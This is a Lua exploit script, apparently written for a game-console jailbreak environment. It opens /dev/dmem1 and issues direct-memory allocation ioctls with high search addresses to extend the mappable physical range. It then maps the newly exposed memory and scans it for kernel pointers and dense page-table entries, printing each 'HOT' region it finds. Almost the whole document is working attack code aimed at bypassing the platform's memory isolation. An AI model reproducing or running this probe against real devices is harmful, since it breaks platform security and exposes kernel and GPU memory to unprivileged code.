-- Try to EXTEND the mappable window into higher physical by allocating high, then scan the
-- newly-exposed range (old high-water .. new) for system structures (PTEs / kernel ptrs / nonzero).
-- If the GPU page tables / framebuffer physically live above the old 4.25GB ceiling AND fall below the
-- new high-water, the ownership gap would then expose them.
syscall.resolve({ getpid=20, open=5, ioctl=54, mmap=0x1dd, munmap=73, set_chicken_switches=0x283 })
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function p(...) print(string.format(...)) end
local BAD=num(uint64("0xffffffffffffffff"))
local F16=num(uint64("0x0e000001"))
local F2M=num(uint64("0x15000001"))
local fd
local function maps(off,size,flags) local va=uint64(syscall.mmap(0,size or 0x4000,3,flags or F16,fd,uint64(off))); if num(va)==BAD or num(va)<=0 then return nil end return va end

-- find current mappable top quickly (probe at 64MB steps until EPERM)
local function find_top()
  local o=num(uint64("0x100000000"))
  local last=o
  while o < num(uint64("0x800000000")) do
    local va=maps(o); if va then num(syscall.munmap(va,0x4000)); last=o else break end
    o=o+0x4000000
  end
  return last,o
end

function main()
  p("[EX] pid=%d",num(syscall.getpid()))
  num(syscall.set_chicken_switches(1))
  local pbuf=memory.alloc(0x20); memory.write_buffer(pbuf,"/dev/dmem1\0")
  fd=num(syscall.open(pbuf,2))
  local t0=find_top(); p("[EX] current mappable top ~%#x",t0)

  -- attempt allocations with HIGH searchStart to push high-water up
  local a=memory.alloc(0x40)
  for _,tgt in ipairs({0x110000000,0x140000000,0x180000000,0x200000000,0x300000000,0x400000000}) do
    memory.write_buffer(a,string.rep("\0",0x40))
    memory.write_qword(a+0x00,uint64(tgt))           -- searchStart
    memory.write_qword(a+0x08,uint64(tgt+0x40000000))-- searchEnd (+1GB)
    memory.write_qword(a+0x10,uint64(0x200000))      -- len 2MB
    memory.write_qword(a+0x18,uint64(0x200000))      -- align 2MB
    memory.write_dword(a+0x20,0)                     -- memtype 0
    local r=num(syscall.ioctl(fd,uint64("0xC0288001"),a))
    local ds=uint64(memory.read_qword(a))
    p("[EX] AllocDirect searchStart=%#x ret=%d (%s) directMemStart=%s",tgt,r,r==0 and "ok" or errs(),hex(ds))
  end

  local t1,f1=find_top(); p("[EX] mappable top after high allocs ~%#x (first-fail ~%#x)",t1,f1)
  if t1<=t0 then p("[EX] high-water NOT extended (allocator refused high ranges). Higher physical unreachable via dmem1."); p("[EX] done"); return end

  -- scan newly-exposed range (t0 .. t1) for content
  p("[EX] scanning newly-exposed %#x .. %#x",t0,t1)
  local ZERO=string.rep("\0",0x40000)
  local o=t0
  while o<=t1 do
    local va=maps(o,0x200000,F2M)
    if va then
      local hot=false
      for c=0,0x200000-1,0x40000 do local s=memory.read_buffer(va+c,0x40000); if s~=ZERO then hot=true break end end
      if hot then
        -- deep: kernel ptrs + PTE pages
        local kh,pd=0,0
        for pg=0,0x200000-1,0x1000 do
          local s=memory.read_buffer(va+pg,0x1000); local i=1; local valid=0
          while i+7<=#s do local b1,b2,b3,b4,b5,b6,b7,b8=s:byte(i,i+7)
            if b8==0xff and b7==0xff and b6==0xff and b5==0xff and b4>=0x80 then kh=kh+1 end
            if (b1%2)==1 and b8==0 and (b4~=0 or b5~=0 or b6~=0) then valid=valid+1 end
            i=i+8 end
          if valid>=200 then pd=pd+1 end
        end
        p("[EX] HOT %#x kVA=%d densePTE=%d sig=%s",o,kh,pd,hex(uint64(memory.read_qword(va))))
      end
      num(syscall.munmap(va,0x200000))
    end
    o=o+0x200000
  end
  p("[EX] done")
end
main()
